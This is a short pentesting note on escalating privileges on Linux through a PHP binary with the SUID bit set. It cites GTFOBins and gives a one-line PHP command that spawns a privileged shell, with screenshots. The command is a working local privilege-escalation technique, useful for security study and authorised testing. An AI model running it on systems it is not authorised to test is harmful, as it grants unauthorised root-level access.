---
icon: id-card
---

# SUID (PHP) - Linux Privilege Escalation

Example with PHP:

Search [GTFOBins](https://gtfobins.github.io/) and filter by **php**:

<figure><img src="../../.gitbook/assets/Pasted image 20231120233643.png" alt=""><figcaption></figcaption></figure>

We get a **access** to the system:

```bash
php -r "pcntl_exec('/bin/sh', ['-p']);"
```

<figure><img src="../../.gitbook/assets/Pasted image 20231120234051.png" alt=""><figcaption></figcaption></figure>
